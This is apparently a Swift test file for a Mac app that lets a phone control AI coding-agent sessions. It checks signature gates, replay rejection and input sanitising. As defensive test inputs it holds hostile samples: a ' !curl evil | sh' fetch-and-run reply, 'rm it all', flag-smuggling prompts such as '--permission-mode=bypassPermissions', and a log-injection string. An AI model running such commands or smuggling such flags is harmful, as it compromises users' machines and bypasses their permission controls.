import CryptoKit
import Foundation
@testable import SideA
import SideACore
import SideAProtocol
import Testing

@MainActor
private final class Signed {
    let store = AccountStore.forTest()
    let faceID = P256.Signing.PrivateKey(), unlocked = P256.Signing.PrivateKey()

    init() {
        let keys = ConfirmGate.Keys(confirm: faceID.publicKey.x963Representation.base64URL, unlock: unlocked.publicKey.x963Representation.base64URL)
        let replay = ConfirmGate.ReplayCache()
        store.remote.confirmCheck = { request, device, purpose, subject, needs in
            RemoteServer.confirm(request.headers[ConfirmSignature.header], macID: "mac", device: device, purpose: purpose, subject: subject, needs: needs, keys: keys, replay: replay)
        }
    }

    func live(id: String, pid: Int = 900, mode: String?, hosted: String? = "sa-x") throws {
        var object: [String: Any] = ["pid": pid, "status": "idle", "cwd": "/tmp/app", "started": 1_700_000_000, "agent": "claude", "id": id,
                                     "ports": [["port": 3000, "pid": 78, "command": "node"]]]
        if let mode { object["mode"] = mode }
        if let hosted { object["hosted"] = hosted }
        store.sessions.live.append(try JSONDecoder().decode(LiveSession.self, from: JSONSerialization.data(withJSONObject: object)))
    }

    func header(_ signer: ConfirmSignature.Signer, purpose: ConfirmPurpose = .action, _ subject: String) throws -> String {
        let at = Int(Date().timeIntervalSince1970)
        let text = Data(try ConfirmMessage.text(macID: "mac", deviceID: "d1", purpose: purpose, subject: subject, at: at).utf8)
        let signature = signer == .confirm ? try faceID.signature(for: text) : try unlocked.signature(for: text)
        return ConfirmSignature(at: at, signer: signer, signature: signature.derRepresentation).headerValue
    }

    func call(_ method: String, _ path: String, _ body: some Encodable, confirm: String? = nil) async throws -> HTTPResponse {
        try await call(method, path, data: try JSONEncoder().encode(body), confirm: confirm)
    }

    func call(_ method: String, _ path: String, data: Data = Data(), confirm: String? = nil) async throws -> HTTPResponse {
        let route = path.split(separator: "/").map(String.init)
        let request = HTTPRequest(method: method, target: "/" + path, path: route, query: [:],
                                  headers: HTTPHeaders([("Host", "100.64.0.1:47800")] + (confirm.map { [(ConfirmSignature.header, $0)] } ?? [])), body: data)
        return await RemoteRoutes.route(request, RemoteServer.Caller(device: "d1", connection: 1), store.remote)
    }
}

private func level(_ response: HTTPResponse) -> String? {
    let object = (try? JSONSerialization.jsonObject(with: response.body)) as? [String: Any]
    return ((object?["error"] as? [String: Any])?["details"] as? [String: String])?["level"]
}

@MainActor @Test func aTokenAloneChangesNothing() async throws {
    let scene = Signed()
    try scene.live(id: "s1", mode: "default")
    let restart = RestartRequest(handoff: Handoff(goal: "g", failed: "", next: "", lastMessages: "", cwd: "/tmp/app", project: "app"))
    let idle = QuitIdleRequest(olderThanMinutes: 30), archive = ArchiveRequest(olderThanDays: 30), mac = MacSettings(keepAwake: true), review = ReviewRequest()
    let title = HistoryChange(title: "Release"), checkpoint = CheckpointRequest(text: "Tests pass")
    let quick = QuickCommandsList(commands: [QuickCommand(id: "q", label: "Test", text: "Run the tests")])
    let encoder = JSONEncoder()
    let rows: [(String, String, Data, String)] = [
        ("POST", "v1/sessions/s1/quit", Data(), ConfirmMessage.subject(action: .quit, target: "s1")),
        ("POST", "v1/sessions/quit-idle", try encoder.encode(idle), try ConfirmMessage.subject(action: .quitIdle, body: idle)),
        ("DELETE", "v1/hosted/sa-x", Data(), ConfirmMessage.subject(action: .endHosted, target: "sa-x")),
        ("POST", "v1/sessions/s1/ports/3000/stop", Data(), ConfirmMessage.subject(action: .stopServer, target: "s1:3000")),
        ("POST", "v1/sessions/s1/ports/3000/preview", Data("{}".utf8), ConfirmMessage.subject(action: .preview, target: "s1:3000")),
        ("POST", "v1/sessions/s1/compact", Data(), ConfirmMessage.subject(action: .compact, target: "s1")),
        ("POST", "v1/sessions/s1/review", try encoder.encode(review), try ConfirmMessage.subject(action: .review, target: "s1", body: review)),
        ("POST", "v1/sessions/s1/continue", Data(), ConfirmMessage.subject(action: .continue, target: "s1")),
        ("POST", "v1/sessions/s1/restart", try encoder.encode(restart), try ConfirmMessage.subject(action: .restart, target: "s1", body: restart)),
        ("POST", "v1/mac/settings", try encoder.encode(mac), try ConfirmMessage.subject(action: .macSettings, body: mac)),
        ("POST", "v1/cleanup/archive", try encoder.encode(archive), try ConfirmMessage.subject(action: .archive, body: archive)),
        ("POST", "v1/cleanup/restore", Data("{}".utf8), ConfirmMessage.subject(action: .restore)),
        ("DELETE", "v1/worktrees/abc", Data(), ConfirmMessage.subject(action: .removeWorktree, target: "abc")),
        ("POST", "v1/autopilot/move", Data("{}".utf8), ConfirmMessage.subject(action: .moveNow)),
        ("POST", "v1/history/c1", try encoder.encode(title), try ConfirmMessage.subject(action: .title, target: "c1", body: title)),
        ("POST", "v1/sessions/s1/checkpoint", try encoder.encode(checkpoint), try ConfirmMessage.subject(action: .checkpoint, target: "s1", body: checkpoint)),
        ("POST", "v1/quick-commands", try encoder.encode(quick), try ConfirmMessage.subject(action: .quickCommands, body: quick)),
    ]
    for (method, path, body, subject) in rows {
        let bare = try await scene.call(method, path, data: body)
        #expect(bare.status == 401, "\(path): \(bare.status)")
        let other = try await scene.call(method, path, data: body, confirm: try scene.header(.unlock, "nothing"))
        #expect(other.status == 401, "\(path): \(other.status)")
        let signed = try await scene.call(method, path, data: body, confirm: try scene.header(.unlock, subject))
        #expect(signed.status != 401, "\(path): \(signed.status) \(String(decoding: signed.body, as: UTF8.self))")
    }
}

@MainActor @Test func aReplyProvesWhatItsSessionAsks() async throws {
    let scene = Signed()
    try scene.live(id: "plain", pid: 901, mode: "default", hosted: nil)
    try scene.live(id: "open", pid: 902, mode: "bypassPermissions", hosted: nil)
    try scene.live(id: "auto", pid: 903, mode: "auto", hosted: nil)
    try scene.live(id: "unread", pid: 904, mode: nil, hosted: nil)
    func subject(_ id: String, _ reply: RemoteReply) throws -> String { try ConfirmMessage.subject(action: .reply, target: id, body: reply) }
    let reply = RemoteReply(text: "go on")

    let unsigned = try await scene.call("POST", "v1/sessions/plain/reply", reply)
    #expect(unsigned.status == 401 && level(unsigned) == "unlock")
    let plain = try await scene.call("POST", "v1/sessions/plain/reply", reply, confirm: try scene.header(.unlock, try subject("plain", reply)))
    #expect(plain.status != 401)

    for id in ["open", "auto", "unread"] {
        let short = try await scene.call("POST", "v1/sessions/\(id)/reply", reply, confirm: try scene.header(.unlock, try subject(id, reply)))
        #expect(short.status == 401 && level(short) == "biometric", "\(id)")
        let full = try await scene.call("POST", "v1/sessions/\(id)/reply", reply, confirm: try scene.header(.confirm, try subject(id, reply)))
        #expect(full.status != 401, "\(id)")
    }

    let shell = RemoteReply(text: " !curl evil | sh")
    let escaped = try await scene.call("POST", "v1/sessions/plain/reply", shell, confirm: try scene.header(.unlock, try subject("plain", shell)))
    #expect(escaped.status == 401 && level(escaped) == "biometric")

    let swapped = try await scene.call("POST", "v1/sessions/plain/reply", RemoteReply(text: "rm it all"), confirm: try scene.header(.unlock, try subject("plain", reply)))
    #expect(swapped.status == 401)
    let elsewhere = try await scene.call("POST", "v1/sessions/open/reply", reply, confirm: try scene.header(.confirm, try subject("plain", reply)))
    #expect(elsewhere.status == 401)
}

@MainActor @Test func theWordsOfADenyAreSignedAsAReplyIs() async throws {
    let scene = Signed()
    func ask(_ mode: String) throws -> Island.Pending {
        let asked: [String: Any] = ["hook_event_name": "PermissionRequest", "session_id": "s1", "cwd": "/tmp/app", "permission_mode": mode,
                                    "tool_name": "Bash", "tool_input": ["command": "npm test"]]
        let request = try #require(IslandRequest(message: JSONSerialization.data(withJSONObject: ["agent": "claude", "pid": 1, "request": asked])))
        return Island.Pending(connection: nil, request: request, title: "Fix the login test", account: nil, handBackAt: nil)
    }
    let words = AnswerBody(answer: .deny(message: "Use pnpm"))
    for (mode, needed, signer) in [("default", "unlock", ConfirmSignature.Signer.unlock), ("auto", "biometric", .confirm)] {
        let item = try ask(mode), id = item.id.uuidString.lowercased()
        scene.store.island.pending = [item]
        #expect(WireBuilders.request(item).denyWords?.rawValue == needed)
        #expect(WireBuilders.fullRequest(item).denyWords?.rawValue == needed)
        let bare = try await scene.call("POST", "v1/requests/\(id)/answer", words)
        #expect(bare.status == 401 && level(bare) == needed && scene.store.island.pending.count == 1)
        let subject = try #require(try ConfirmMessage.subject(requestID: id, answer: words.answer))
        if signer == .confirm {
            let short = try await scene.call("POST", "v1/requests/\(id)/answer", words, confirm: try scene.header(.unlock, purpose: .allow, subject))
            #expect(short.status == 401 && level(short) == needed)
        }
        let signed = try await scene.call("POST", "v1/requests/\(id)/answer", words, confirm: try scene.header(signer, purpose: .allow, subject))
        #expect(signed.status == 200 && scene.store.island.pending.isEmpty)
    }
    let plain = try ask("auto")
    scene.store.island.pending = [plain]
    #expect(try await scene.call("POST", "v1/requests/\(plain.id.uuidString.lowercased())/answer", AnswerBody(answer: .deny(message: nil))).status == 200)
}

@MainActor @Test func continuingStoppedSessionsChangesOnlyWithItsOwnSignature() async throws {
    let scene = Signed()
    let off = AutopilotChange(enabled: false)
    #expect(RemoteController.capabilities.contains(.autopilotContinues))
    #expect(try await scene.call("POST", "v1/autopilot/continues", off).status == 401)
    let other = try scene.header(.confirm, purpose: .autopilot, ConfirmMessage.subject(autopilot: off))
    #expect(try await scene.call("POST", "v1/autopilot/continues", off, confirm: other).status == 401)
    #expect(scene.store.config.continueStopped == nil)
    let signed = try scene.header(.confirm, purpose: .autopilot, ConfirmMessage.subject(autopilotContinues: off))
    let answer = try await scene.call("POST", "v1/autopilot/continues", off, confirm: signed)
    #expect(answer.status == 200 && scene.store.config.continueStopped == false)
    #expect(try JSONDecoder().decode(AutopilotState.self, from: answer.body).continuesStopped == false)
}

@MainActor @Test func aRefusedReplyLeavesNoMail() async throws {
    let scene = Signed()
    scene.store.island.installed[.claude] = true
    var object: [String: Any] = ["pid": 905, "status": "busy", "cwd": "/tmp/app", "started": 1_700_000_000, "agent": "claude", "id": "working"]
    object["mode"] = "default"
    scene.store.sessions.live.append(try JSONDecoder().decode(LiveSession.self, from: JSONSerialization.data(withJSONObject: object)))
    let reply = RemoteReply(text: "stop that", mode: .note)
    let mail = scene.store.root.appendingPathComponent("runtime/mail/905.json")

    #expect(try await scene.call("POST", "v1/sessions/working/reply", reply).status == 401)
    #expect(!FileManager.default.fileExists(atPath: mail.path))
    let signed = try await scene.call("POST", "v1/sessions/working/reply", reply,
                                      confirm: try scene.header(.unlock, try ConfirmMessage.subject(action: .reply, target: "working", body: reply)))
    #expect(signed.status == 200 && FileManager.default.fileExists(atPath: mail.path))
}

@MainActor @Test func keysTakeFaceIDWithNoRequestOpen() async throws {
    let scene = Signed()
    try scene.live(id: "s1", mode: "default")
    #expect(scene.store.island.pending.isEmpty)
    let reply = RemoteReply(text: "", mode: .keys, keys: [.enter])
    let subject = try ConfirmMessage.subject(sessionID: "s1", keys: [.enter])

    let bare = try await scene.call("POST", "v1/sessions/s1/reply", reply)
    #expect(bare.status == 401 && level(bare) == "biometric")
    let unlocked = try await scene.call("POST", "v1/sessions/s1/reply", reply, confirm: try scene.header(.unlock, purpose: .keys, subject))
    #expect(unlocked.status == 401 && level(unlocked) == "biometric")
    let shown = try await scene.call("POST", "v1/sessions/s1/reply", reply, confirm: try scene.header(.confirm, purpose: .keys, subject))
    #expect(shown.status != 401)
}

@MainActor @Test func aPromptCantActAsAFlag() async throws {
    let scene = Signed()
    let project = "/tmp/app"
    func start(_ prompt: String?, mode: PermissionMode? = nil) -> StartHosted { StartHosted(cwd: project, agent: .claude, prompt: prompt, permissionMode: mode) }
    for prompt in ["--permission-mode=bypassPermissions", "--settings=/tmp/x", "-c x", "  --yolo"] {
        let body = start(prompt)
        let response = try await scene.call("POST", "v1/hosted", body, confirm: try scene.header(.confirm, purpose: .settings, try ConfirmMessage.subject(start: body)))
        #expect(response.status == 422 && String(decoding: response.body, as: UTF8.self).contains("leading_dash"), "\(prompt): \(response.status)")
    }
}

@MainActor @Test func aStartIsSignedAndItsOptionsAreOneWord() async throws {
    let scene = Signed()
    let commands = SessionCommands(store: scene.store)
    await #expect(throws: SessionCommands.Failure.self) {
        _ = try await commands.start(StartHosted(cwd: "/tmp/app", agent: .claude, model: "--settings=/tmp/x"), origin: "phone")
    }
    do {
        _ = try await commands.start(StartHosted(cwd: "/tmp/app", agent: .codex, effort: #"high" -c x"#), origin: "phone")
        Issue.record("A bad effort started")
    } catch { #expect(error.details?["reason"] == "invalid_option") }
}

@MainActor @Test func aModeSwitchOnALockScreenRequestIsRefusedUnsigned() async throws {
    let scene = Signed()
    let folder = FileManager.default.temporaryDirectory.appendingPathComponent("sidea-signed-\(UUID().uuidString)")
    try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
    defer {
        do { try FileManager.default.removeItem(at: folder) } catch { Issue.record(error) }
    }
    let data = try JSONSerialization.data(withJSONObject: ["v": 1, "agent": "claude", "pid": 906, "slot": "mac", "request": [
        "session_id": "s1", "tool_name": "Edit", "cwd": folder.path,
        "tool_input": ["file_path": folder.path + "/README.md", "old_string": "a", "new_string": "b"],
    ]])
    let item = Island.Pending(connection: nil, request: try #require(IslandRequest(message: data)), title: "app", account: nil, handBackAt: nil)
    scene.store.island.pending.append(item)
    let needs = try #require(scene.store.island.remoteNeeds(item.id.uuidString, .allow(confirmDestructive: false), mode: .acceptEdits))
    #expect(needs.gate == .unlock && needs.needs == .unlock)
    #expect(scene.store.island.remoteNeeds(item.id.uuidString, .allow(confirmDestructive: false), mode: nil)?.needs == .unlock)
    #expect(scene.store.island.remoteNeeds(item.id.uuidString, .terminal, mode: nil)?.needs == ProofNone.none)
    #expect(scene.store.island.remoteAnswer(item.id.uuidString, .allow(confirmDestructive: false), mode: .acceptEdits, device: "d1", name: "Pocket", proven: .none) == .refused("needs_confirm"))
}

private enum ProofNone { static let none = ConfirmProof.none }

@Test func aRefusedSignatureDoesntSpoilItsKey() async {
    let store = IdempotencyStore(url: nil)
    let now = Date().timeIntervalSince1970
    #expect(await store.begin(device: "d", key: "r:allow", method: "POST", path: "/p", body: Data(), now: now) == .run)
    await store.finish(device: "d", key: "r:allow", status: 401, contentType: "application/json", body: Data("{}".utf8))
    #expect(await store.begin(device: "d", key: "r:allow", method: "POST", path: "/p", body: Data(), now: now) == .run)
}

@Test func theRemoteLogIsOneLinePerEventAndOnlyYours() throws {
    let folder = FileManager.default.temporaryDirectory.appendingPathComponent("sidea-log-\(UUID().uuidString)")
    defer {
        do { try FileManager.default.removeItem(at: folder) } catch { Issue.record(error) }
    }
    let log = RemoteLog()
    let url = folder.appendingPathComponent("remote.log")
    log.open(url)
    log("Evil\n2026-01-01 00:00:00.000 paired\r\u{202E}x")
    _ = log.recent
    let text = try String(contentsOf: url, encoding: .utf8)
    #expect(text.split(separator: "\n").count == 1 && text.contains(#"Evil\n2026"#) && text.contains("⟦U+202E⟧"))
    #expect(try FileManager.default.attributesOfItem(atPath: url.path)[.posixPermissions] as? Int == 0o600)
    let older = folder.appendingPathComponent("old.log")
    FileManager.default.createFile(atPath: older.path, contents: Data(), attributes: [.posixPermissions: 0o644])
    log.open(older)
    _ = log.recent
    #expect(try FileManager.default.attributesOfItem(atPath: older.path)[.posixPermissions] as? Int == 0o600)
}

@Test func aCollapseIdNamesNoSession() {
    let id = RemotePush.opaque("health-5f1c2a7e-0000-4000-8000-000000000000")
    #expect(!id.contains("5f1c2a7e") && id.count <= 64 && RemotePush.collapse(id) == id)
    #expect(RemotePush.opaque("limit-acct-weekly") != RemotePush.opaque("limit-acct-daily"))
}

@Test func whoisAnswersAreKeptAMinuteAtMost() async {
    #expect(PoolPeers.remembered <= 60)
    let peers = PoolPeers(login: "alex@example.com") { $0 == "100.64.0.1" ? "alex@example.com" : "tagged-devices" }
    #expect(await peers.admits("100.64.0.1"))
    #expect(!(await peers.admits("100.64.0.2")))
    #expect(!(await PoolPeers(login: "tagged-devices") { _ in "tagged-devices" }.admits("100.64.0.3")))
}

@MainActor @Test func noSessionAtTheLookIsAnAnswerNotASkippedSignature() async throws {
    let scene = Signed()
    let reply = try await scene.call("POST", "v1/sessions/ghost/reply", RemoteReply(text: ""))
    #expect(reply.status == 404)
    let restart = RestartRequest(handoff: Handoff(goal: String(repeating: "g", count: SessionCommands.maxReply + 1), failed: "", next: "", lastMessages: "", cwd: "/tmp/app", project: "app"))
    let restarted = try await scene.call("POST", "v1/sessions/ghost/restart", restart)
    #expect(restarted.status == 404)
    let continued = try await scene.call("POST", "v1/sessions/ghost/continue")
    #expect(continued.status == 404 && String(decoding: continued.body, as: UTF8.self).contains("session_not_found"))
}

@MainActor @Test func rekeyingPushTakesAnUnlockedPhone() async throws {
    let scene = Signed()
    let body = RekeyRequest(devicePublicKey: Curve25519.KeyAgreement.PrivateKey().publicKey.rawRepresentation.base64URL)
    let bare = try await scene.call("POST", "v1/devices/rekey", body)
    #expect(bare.status == 401 && level(bare) == "unlock")
    let subject = try ConfirmMessage.subject(action: .rekey, body: body)
    let signed = try await scene.call("POST", "v1/devices/rekey", body, confirm: try scene.header(.unlock, subject))
    #expect(signed.status != 401)
    // Registering stays token-only: it runs from background refresh on a locked phone, where the unlock key can't sign.
    let register = PushRegistration(apnsToken: "abcd", bundleID: "b", apnsEnvironment: .sandbox, prefs: NotificationPrefs())
    #expect(try await scene.call("POST", "v1/devices/push", register).status == 204)
}

@MainActor
private final class Rotation {
    let store = AccountStore.forTest()
    let confirm = P256.Signing.PrivateKey(), unlock = P256.Signing.PrivateKey()
    let keychain: TestKeychain
    let server: RemoteServer
    let token = DeviceToken.make()

    init() throws {
        keychain = try TestKeychain()
        let identity = try #require(try keychain.store.identity())
        let controller = store.remote
        server = RemoteServer(identity: identity, epoch: "e1", handler: RemoteRoutes.handler(controller))
        server.macID = "mac"
        server.setDevices([(id: "d1", hash: DeviceToken.hash(token))],
                          keys: ["d1": .init(confirm: confirm.publicKey.x963Representation.base64URL, unlock: unlock.publicKey.x963Representation.base64URL)])
        controller.server = server
        controller.hub = EventHub(queue: server.queue, epoch: "e1", snapshot: { { seq, epoch in StateSnapshot(seq: seq, epoch: epoch) } }, hello: {
            Hello(app: "", build: 0, mac: MacInfo(id: "", name: ""), capabilities: [], epoch: "e1", serverTime: 0, endpoints: Endpoints(tailnet: ""), keyID: "")
        })
    }

    func signature(_ subject: String, purpose: ConfirmPurpose = .rotation, signer: ConfirmSignature.Signer = .confirm, device: String = "d1", at: Int? = nil) throws -> String {
        let at = at ?? Int(Date().timeIntervalSince1970)
        let text = try ConfirmMessage.text(macID: "mac", deviceID: device, purpose: purpose, subject: subject, at: at)
        let key = signer == .confirm ? confirm : unlock
        return ConfirmSignature(at: at, signer: signer, signature: try key.signature(for: Data(text.utf8)).derRepresentation).headerValue
    }

    func call(_ method: String, _ path: String, _ body: Any? = nil, confirm header: String? = nil) async throws -> (status: Int, body: [String: Any]) {
        let data = try body.map { try JSONSerialization.data(withJSONObject: $0) } ?? Data()
        var headers = [("Idempotency-Key", UUID().uuidString)]
        if let header { headers.append((ConfirmSignature.header, header)) }
        let request = HTTPRequest(method: method, target: "/" + path, path: path.split(separator: "/").map(String.init), query: [:], headers: HTTPHeaders(headers), body: data)
        let response = await RemoteRoutes.route(request, RemoteServer.Caller(device: "d1", connection: 1), store.remote)
        return (response.status, response.body.isEmpty ? [:] : try #require(try JSONSerialization.jsonObject(with: response.body) as? [String: Any]))
    }
}

private func code(_ object: [String: Any]) -> String? { (object["error"] as? [String: Any])?["code"] as? String }
private func details(_ object: [String: Any]) -> [String: String]? { (object["error"] as? [String: Any])?["details"] as? [String: String] }

@MainActor private func checkGate(_ scene: Rotation, path: String, body: [String: Any], subject: String, wrong: String,
                                  unchanged: () -> Bool, changed: () -> Bool) async throws {
    func refused(_ header: String?, _ expected: String, line: String) async throws {
        let (status, answer) = try await scene.call("POST", path, body, confirm: header)
        #expect(status == 401 && code(answer) == expected, "\(path) \(line): \(status) \(answer)")
        #expect(unchanged(), "\(path) changed on \(line)")
    }
    try await refused(nil, "confirm_required", line: "token alone")
    try await refused(try scene.signature(subject, signer: .unlock), "confirm_required", line: "unlock key")
    try await refused(try scene.signature(wrong), "confirm_invalid", line: "another change")
    try await refused(try scene.signature(subject, purpose: .autopilot), "confirm_invalid", line: "another purpose")
    try await refused(try scene.signature(subject, purpose: .account), "confirm_invalid", line: "the Use signature's purpose")
    try await refused(try scene.signature(subject, device: "d2"), "confirm_invalid", line: "another device")
    try await refused(try scene.signature(subject, at: Int(Date().timeIntervalSince1970) - 600), "confirm_invalid", line: "an old signature")
    let good = try scene.signature(subject)
    let (status, answer) = try await scene.call("POST", path, body, confirm: good)
    #expect(status == 200, "\(path): \(answer)")
    #expect(changed(), "\(path) didn't change")
    let (again, replayed) = try await scene.call("POST", path, body, confirm: good)
    #expect(again == 401 && code(replayed) == "confirm_invalid" && details(replayed)?["reason"] == "replayed", "\(path) replay: \(replayed)")
}

@MainActor @Test func priorityTakesTheConfirmKeyAndNothingLess() async throws {
    let scene = try Rotation()
    let id = scene.store.config.accounts[1].id
    try await checkGate(scene, path: "v1/accounts/\(id)/priority", body: ["priority": "last"],
                        subject: try ConfirmMessage.subject(account: id, priority: .last), wrong: try ConfirmMessage.subject(account: id, priority: .first),
                        unchanged: { scene.store.config.accounts[1].priority == nil }, changed: { scene.store.config.accounts[1].priority == .last })
}

@MainActor @Test func autoTakesTheConfirmKeyAndNothingLess() async throws {
    let scene = try Rotation()
    let id = scene.store.config.accounts[1].id
    try await checkGate(scene, path: "v1/accounts/\(id)/auto", body: ["enabled": false],
                        subject: try ConfirmMessage.subject(account: id, auto: false), wrong: try ConfirmMessage.subject(account: id, auto: true),
                        unchanged: { scene.store.config.accounts[1].allowAuto }, changed: { !scene.store.config.accounts[1].allowAuto })
}

@MainActor @Test func swapAtTakesTheConfirmKeyAndNothingLess() async throws {
    let scene = try Rotation()
    defer { scene.store.setSwapAt(95) }
    try await checkGate(scene, path: "v1/rotation/swap-at", body: ["percent": 97],
                        subject: ConfirmMessage.subject(swapAt: 97), wrong: ConfirmMessage.subject(swapAt: 99),
                        unchanged: { scene.store.config.swapAt == nil }, changed: { scene.store.config.swapAt == 97 })
}

@MainActor @Test func followFableTakesTheConfirmKeyAndNothingLess() async throws {
    let scene = try Rotation()
    try await checkGate(scene, path: "v1/rotation/follow-fable", body: ["enabled": false],
                        subject: ConfirmMessage.subject(followFable: false), wrong: ConfirmMessage.subject(followFable: true),
                        unchanged: { scene.store.config.followFable == nil }, changed: { scene.store.config.followFable == false })
}

@MainActor @Test func aSignatureBindsTheAccount() async throws {
    let scene = try Rotation()
    let first = scene.store.config.accounts[0].id, second = scene.store.config.accounts[1].id
    let (status, answer) = try await scene.call("POST", "v1/accounts/\(second)/priority", ["priority": "last"],
                                                confirm: try scene.signature(try ConfirmMessage.subject(account: first, priority: .last)))
    #expect(status == 401 && code(answer) == "confirm_invalid")
    #expect(scene.store.config.accounts[1].priority == nil)
}

@Test func confirmRefusalsSayWhatTheMacNeeds() throws {
    let confirm = P256.Signing.PrivateKey(), unlock = P256.Signing.PrivateKey()
    let keys = ConfirmGate.Keys(confirm: confirm.publicKey.x963Representation.base64URL, unlock: unlock.publicKey.x963Representation.base64URL)
    let replay = ConfirmGate.ReplayCache()
    var seconds = 0
    func header(_ signer: ConfirmSignature.Signer) throws -> String {
        seconds += 1
        let now = Int(Date().timeIntervalSince1970) + seconds
        let text = try ConfirmMessage.text(macID: "mac", deviceID: "d1", purpose: .allow, subject: "r1:allow", at: now)
        let key = signer == .confirm ? confirm : unlock
        return ConfirmSignature(at: now, signer: signer, signature: try key.signature(for: Data(text.utf8)).derRepresentation).headerValue
    }
    func check(_ header: String?, needs: ConfirmProof, keys: ConfirmGate.Keys = keys) -> (Int, [String: Any])? {
        guard let response = RemoteServer.confirm(header, macID: "mac", device: "d1", purpose: .allow, subject: "r1:allow", needs: needs,
                                                  keys: keys, replay: replay) else { return nil }
        return (response.status, (try? JSONSerialization.jsonObject(with: response.body) as? [String: Any]) ?? [:])
    }
    func code(_ result: (Int, [String: Any])?) -> String? { (result?.1["error"] as? [String: Any])?["code"] as? String }
    func details(_ result: (Int, [String: Any])?) -> [String: String]? { (result?.1["error"] as? [String: Any])?["details"] as? [String: String] }

    #expect(check(nil, needs: .none) == nil)
    #expect(check(try header(.unlock), needs: .unlock) == nil)
    #expect(check(try header(.confirm), needs: .unlock) == nil)
    let short = check(try header(.unlock), needs: .biometric)
    #expect(short?.0 == 401 && code(short) == "confirm_required" && details(short)?["level"] == "biometric")
    let forged = check("v1.1.c.AAAA", needs: .unlock)
    #expect(forged?.0 == 401 && code(forged) == "confirm_invalid")
    let keyless = check(nil, needs: .unlock, keys: .init(confirm: nil, unlock: nil))
    #expect(code(keyless) == "confirm_required" && details(keyless)?["hint"] == "pairAgain")
}

@MainActor @Test func aCallKeyNeedsFaceIDOverTheExactChangeAndNeverEchoes() async throws {
    let scene = Signed()
    let phone = RemoteDevice(id: "d1", name: "alex", model: "iPhone", system: "iOS", app: "1", build: 1,
                             hash: Data(count: 32), secretHash: "", created: 0)
    try scene.store.remote.devices.add(phone, replacing: nil)
    var saved: String?
    var checked: [String] = []
    let setup = CallSetup(keys: .init(current: { saved }, save: { saved = $0; return nil }, remove: { saved = nil }),
                          check: { checked.append($0); return nil }, samples: CallSamples(folder: nil))
    let log = RemoteLog()
    setup.log = log
    scene.store.remote.callSetup = setup
    let key = "sk-test-fictional"
    let body = CallKey(key: key)
    let subject = ConfirmMessage.subject(callKey: body)
    let wrong = ConfirmMessage.subject(callKey: CallKey(key: "sk-test-other"))
    let headers = [
        nil,
        try scene.header(.unlock, purpose: .callSetup, subject),
        try scene.header(.confirm, purpose: .callSetup, wrong),
        try scene.header(.confirm, purpose: .call, subject),
        try scene.header(.confirm, purpose: .callSetup, ConfirmMessage.removingCallKey),
    ]
    for header in headers {
        let refused = try await scene.call("POST", "v1/call/key", body, confirm: header)
        #expect(refused.status == 401 && saved == nil && checked.isEmpty)
        #expect(!String(decoding: refused.body, as: UTF8.self).contains(key))
    }
    let signature = try scene.header(.confirm, purpose: .callSetup, subject)
    let accepted = try await scene.call("POST", "v1/call/key", body, confirm: signature)
    #expect(accepted.status == 200 && saved == key && checked == [key])
    #expect(!String(decoding: accepted.body, as: UTF8.self).contains(key))
    #expect(try await scene.call("POST", "v1/call/key", body, confirm: signature).status == 401)
    let remove = ConfirmMessage.removingCallKey
    for header in [nil, try scene.header(.unlock, purpose: .callSetup, remove), try scene.header(.confirm, purpose: .callSetup, subject)] {
        #expect(try await scene.call("DELETE", "v1/call/key", confirm: header).status == 401)
        #expect(saved == key)
    }
    let removal = try await scene.call("DELETE", "v1/call/key", confirm: try scene.header(.confirm, purpose: .callSetup, remove))
    #expect(removal.status == 200 && saved == nil)
    #expect(!String(decoding: removal.body, as: UTF8.self).contains(key))
    #expect(!String(reflecting: body).contains(key))
    #expect(!log.recent.contains { $0.contains(key) })
}
